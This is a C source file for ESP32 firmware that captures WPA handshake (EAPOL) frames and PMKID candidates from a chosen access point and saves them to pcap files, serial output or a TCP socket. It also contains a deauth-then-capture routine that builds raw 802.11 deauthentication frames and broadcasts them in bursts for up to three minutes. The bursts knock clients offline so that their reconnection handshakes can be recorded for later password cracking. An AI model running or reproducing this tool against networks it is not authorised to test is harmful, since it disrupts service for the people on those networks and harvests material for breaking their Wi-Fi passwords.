#include <string.h>
#include "capture.h"
#include "wifi_mgr.h"
#include "pcap.h"
#include "esp_wifi.h"
#include "app_log.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

static const char *TAG = "capture";
static uint8_t s_bssid[6];
static bool s_has_bssid = false;
static volatile bool s_run = false;
static volatile bool s_smart = false;
static TaskHandle_t s_dc_task = NULL;
static volatile bool s_dc_run = false;

static inline uint16_t u16(const uint8_t *p){ return p[0] | ((uint16_t)p[1]<<8); }
static inline bool is_bcast(const uint8_t *m){ return m[0]==0xff&&m[1]==0xff&&m[2]==0xff&&m[3]==0xff&&m[4]==0xff&&m[5]==0xff; }

static bool matches_bssid(const uint8_t *frame)
{
    if (!s_has_bssid) return true;
    const uint8_t *a1 = frame + 4;  // addr1
    const uint8_t *a2 = frame + 10; // addr2
    const uint8_t *a3 = frame + 16; // addr3
    return memcmp(a1,s_bssid,6)==0 || memcmp(a2,s_bssid,6)==0 || memcmp(a3,s_bssid,6)==0 || is_bcast(a1);
}

static void parse_eapol(const uint8_t *p, uint16_t len)
{
    // Very small heuristic: locate LLC/SNAP ethertype 0x888e
    int off = -1;
    // try common offsets for qos/non-qos data
    int candidates[] = {24+8, 26+8, 30+8, 24, 30};
    for (size_t i=0;i<sizeof(candidates)/sizeof(candidates[0]);i++){
        int o=candidates[i];
        if (o+2 < len && p[o]==0x88 && p[o+1]==0x8e) { off=o; break; }
    }
    if (off < 0) return;
    app_state_get()->eapol_count++;
    // PMKID heuristic: in EAPOL-Key msg1, key data may contain RSN PMKID KDE (dd 14 00 0f ac 04 ...)
    for (int i = off; i + 8 < len; i++) {
        if (p[i]==0xdd && p[i+2]==0x00 && p[i+3]==0x0f && p[i+4]==0xac && p[i+5]==0x04) {
            app_state_get()->pmkid_count++;
            ESP_LOGW(TAG, "PMKID candidate seen (count=%u)", (unsigned)app_state_get()->pmkid_count);
            break;
        }
    }
    ESP_LOGI(TAG, "EAPOL frame captured (total=%u)", (unsigned)app_state_get()->eapol_count);
}

static void capture_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    if (!s_run) return;
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *p = pkt->payload;
    uint16_t len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;
    if (!matches_bssid(p)) return;

    uint16_t fc = u16(p);
    uint8_t ftype = (fc >> 2) & 0x3;
    bool is_data = (ftype == 2);
    bool maybe_eapol = false;
    if (is_data) {
        for (int i = 24; i + 2 < (int)len && i < 60; i++) {
            if (p[i] == 0x88 && p[i+1] == 0x8e) { maybe_eapol = true; break; }
        }
    }
    uint8_t st = (fc >> 4) & 0xf;
    bool mgmt_keep = (ftype == 0) && (st==8 || st==4 || st==5 || st==0 || st==1 || st==2 || st==3 || st==11);

    if (s_smart) {
        /* Smart capture (SPIFFS-friendly): save ONLY EAPOL frames.
         * This keeps the pcap tiny and focused on handshakes/PMKID. */
        if (maybe_eapol) {
            if (pcap_is_open()) pcap_write_packet(p, len, pkt->rx_ctrl.rssi);
            parse_eapol(p, len);
        }
        return;
    }

    // Normal capture: save EAPOL + adjacent mgmt (beacon/probe/auth/assoc) for target
    if (maybe_eapol || mgmt_keep) {
        if (pcap_is_open()) pcap_write_packet(p, len, pkt->rx_ctrl.rssi);
    }
    if (maybe_eapol) parse_eapol(p, len);
}

static esp_err_t capture_start_internal(const uint8_t bssid[6], uint8_t channel, pcap_sink_t sink, int fd, bool smart)
{
    if (s_run) capture_stop();
    s_run = false;
    s_smart = smart;
    if (bssid) { memcpy(s_bssid, bssid, 6); s_has_bssid = true; memcpy(app_state_get()->target_bssid, bssid, 6); app_state_get()->has_target = true; }
    else { s_has_bssid = false; app_state_get()->has_target = false; }

    if (sink != PCAP_SINK_NONE) {
        esp_err_t perr;
        if (sink == PCAP_SINK_SERIAL) {
            perr = pcap_open_serial();
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, "(serial)", sizeof(app_state_get()->pcap_file)-1);
        } else if (sink == PCAP_SINK_SOCKET) {
            perr = pcap_open_socket(fd);
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, "(tcp)", sizeof(app_state_get()->pcap_file)-1);
        } else {
            char path[64];
            snprintf(path, sizeof(path), CAPTURE_DIR "/%s_%u.pcap", smart ? "hs" : "eapol", (unsigned)esp_log_timestamp());
            perr = pcap_open_file(path);
            if (perr == ESP_OK) strncpy(app_state_get()->pcap_file, path, sizeof(app_state_get()->pcap_file)-1);
        }
        if (perr != ESP_OK) {
            if (sink != PCAP_SINK_SERIAL) app_log("capture: pcap open failed (%s)", esp_err_to_name(perr));
            s_smart = false;
            return perr;
        }
        app_state_get()->pcap_packets = 0;
    } else {
        app_state_get()->pcap_file[0] = 0;
        app_state_get()->pcap_packets = 0;
    }
    app_state_get()->eapol_count = 0;
    app_state_get()->pmkid_count = 0;
    wifi_mgr_set_channel(channel);
    s_run = true;
    app_state_get()->capturing = true;
    app_state_get()->mode = MODE_CAPTURE;
    bool quiet = (sink == PCAP_SINK_SERIAL);
    char bs[18]="-"; if(s_has_bssid) bssid_to_str(s_bssid,bs,sizeof(bs));
    if (!quiet) {
        app_log("capture: %sstarted ch=%u target=%s (EAPOL/handshake only=%s)", smart?"smart ":"", channel, bs, smart?"yes":"no");
        ESP_LOGI(TAG, "capture start smart=%d ch=%u target=%d", smart, channel, s_has_bssid);
    }
    esp_err_t err = wifi_mgr_start_promisc(capture_cb);
    if (err != ESP_OK) {
        if (!quiet) app_log("capture: promisc start failed: %s", esp_err_to_name(err));
        capture_stop();
        return err;
    }
    return ESP_OK;
}

esp_err_t capture_start(const uint8_t bssid[6], uint8_t channel, bool write_pcap)
{
    return capture_start_internal(bssid, channel, write_pcap ? PCAP_SINK_FILE : PCAP_SINK_NONE, -1, false);
}

esp_err_t capture_start_smart(const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_FILE, -1, true);
}

esp_err_t capture_start_serial(const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_SERIAL, -1, false);
}

esp_err_t capture_start_socket(int fd, const uint8_t bssid[6], uint8_t channel)
{
    return capture_start_internal(bssid, channel, PCAP_SINK_SOCKET, fd, false);
}

esp_err_t capture_stop(void)
{
    bool was_dc = s_dc_run;
    s_dc_run = false;
    s_run = false;
    wifi_mgr_stop_promisc();
    bool was_serial = (pcap_sink() == PCAP_SINK_SERIAL);
    bool was_smart = s_smart;
    uint32_t pkts = app_state_get()->pcap_packets;
    uint32_t eap = app_state_get()->eapol_count;
    uint32_t pmk = app_state_get()->pmkid_count;
    uint32_t drops = pcap_dropped();
    pcap_close();
    s_smart = false;
    app_state_get()->capturing = false;
    if (was_dc) {
        app_state_get()->active = false;
    }
    if (app_state_get()->mode == MODE_CAPTURE || (was_dc && app_state_get()->mode == MODE_ACTIVE)) app_state_get()->mode = MODE_IDLE;
    if (!was_serial) {
        app_log("capture: stopped%s eapol=%u pmkid=%u pkts=%u drops=%u", was_smart?" (smart)":"", (unsigned)eap, (unsigned)pmk, (unsigned)pkts, (unsigned)drops);
        ESP_LOGI(TAG, "capture stopped smart=%d eapol=%u pmkid=%u drops=%u", was_smart, (unsigned)eap, (unsigned)pmk, (unsigned)drops);
    }
    return ESP_OK;
}


typedef struct { uint8_t bssid[6]; uint8_t channel; int deauth_sec; int capture_sec; } dc_cfg_t;
static dc_cfg_t s_dc;

static void build_deauth_frame(uint8_t *f, size_t *len, const uint8_t bssid[6], const uint8_t dst[6])
{
    memset(f, 0, 26);
    f[0] = 0xc0; f[1] = 0x00;
    memcpy(f+4, dst, 6); memcpy(f+10, bssid, 6); memcpy(f+16, bssid, 6);
    f[24] = 0x07; f[25] = 0x00; /* reason: class 3 frame from nonassoc STA */
    *len = 26;
}

static void deauth_then_capture_task(void *arg)
{
    (void)arg;
    dc_cfg_t cfg = s_dc;
    const uint8_t bcast[6] = {0xff,0xff,0xff,0xff,0xff,0xff};
    char bs[18]; bssid_to_str(cfg.bssid, bs, sizeof(bs));

    app_log("deauth-capture: phase 1 deauth %ds ch=%u target=%s", cfg.deauth_sec, cfg.channel, bs);
    wifi_mgr_set_channel(cfg.channel);
    /* Make sure promisc is off while TXing deauth bursts */
    wifi_mgr_stop_promisc();

    TickType_t start = xTaskGetTickCount();
    uint32_t sent = 0;
    while (s_dc_run && (xTaskGetTickCount() - start) < pdMS_TO_TICKS(cfg.deauth_sec * 1000)) {
        uint8_t frame[26]; size_t flen;
        build_deauth_frame(frame, &flen, cfg.bssid, bcast);
        /* also deauth from client->ap direction (broadcast as src->dst variant not perfect, but common) */
        for (int i=0;i<20 && s_dc_run;i++) {
            esp_wifi_80211_tx(WIFI_IF_STA, frame, flen, false);
            sent++;
            vTaskDelay(pdMS_TO_TICKS(20));
        }
        vTaskDelay(pdMS_TO_TICKS(200));
    }
    app_log("deauth-capture: deauth done sent=%u, starting smart capture", (unsigned)sent);

    if (!s_dc_run) { app_state_get()->active = false; s_dc_task = NULL; vTaskDelete(NULL); return; }

    /* phase 2: smart capture (EAPOL only) to SPIFFS */
    app_state_get()->active = false;
    esp_err_t err = capture_start_smart(cfg.bssid, cfg.channel);
    if (err != ESP_OK) {
        app_log("deauth-capture: capture start failed: %s", esp_err_to_name(err));
        s_dc_run = false;
        app_state_get()->active = false;
        app_state_get()->mode = MODE_IDLE;
        s_dc_task = NULL;
        vTaskDelete(NULL);
        return;
    }

    TickType_t cap_start = xTaskGetTickCount();
    while (s_dc_run && app_state_get()->capturing) {
        if ((xTaskGetTickCount() - cap_start) > pdMS_TO_TICKS(cfg.capture_sec * 1000)) break;
        /* stop early if we got a solid handshake (4 eapol frames is a good hint) */
        if (app_state_get()->eapol_count >= 4) {
            app_log("deauth-capture: eapol=%u seen, stopping early", (unsigned)app_state_get()->eapol_count);
            break;
        }
        vTaskDelay(pdMS_TO_TICKS(250));
    }

    if (app_state_get()->capturing) capture_stop();
    s_dc_run = false;
    app_state_get()->active = false;
    if (app_state_get()->mode == MODE_ACTIVE) app_state_get()->mode = MODE_IDLE;
    app_log("deauth-capture: finished eapol=%u pmkid=%u pkts=%u", (unsigned)app_state_get()->eapol_count, (unsigned)app_state_get()->pmkid_count, (unsigned)app_state_get()->pcap_packets);
    s_dc_task = NULL;
    vTaskDelete(NULL);
}

esp_err_t capture_start_deauth_then_smart(const uint8_t bssid[6], uint8_t channel, int deauth_sec, int capture_sec)
{
    if (!bssid) return ESP_ERR_INVALID_ARG;
    if (s_dc_run || s_run) return ESP_ERR_INVALID_STATE;
    if (deauth_sec <= 0) deauth_sec = 60;
    if (deauth_sec > 180) deauth_sec = 180;
    if (capture_sec <= 0) capture_sec = 90;
    if (capture_sec > 300) capture_sec = 300;
    memcpy(s_dc.bssid, bssid, 6);
    s_dc.channel = channel ? channel : 1;
    s_dc.deauth_sec = deauth_sec;
    s_dc.capture_sec = capture_sec;
    s_dc_run = true;
    app_state_get()->active = true;
    app_state_get()->mode = MODE_ACTIVE;
    if (xTaskCreate(deauth_then_capture_task, "dcap", 4096, NULL, 5, &s_dc_task) != pdPASS) {
        s_dc_run = false;
        app_state_get()->active = false;
        app_state_get()->mode = MODE_IDLE;
        return ESP_ERR_NO_MEM;
    }
    return ESP_OK;
}
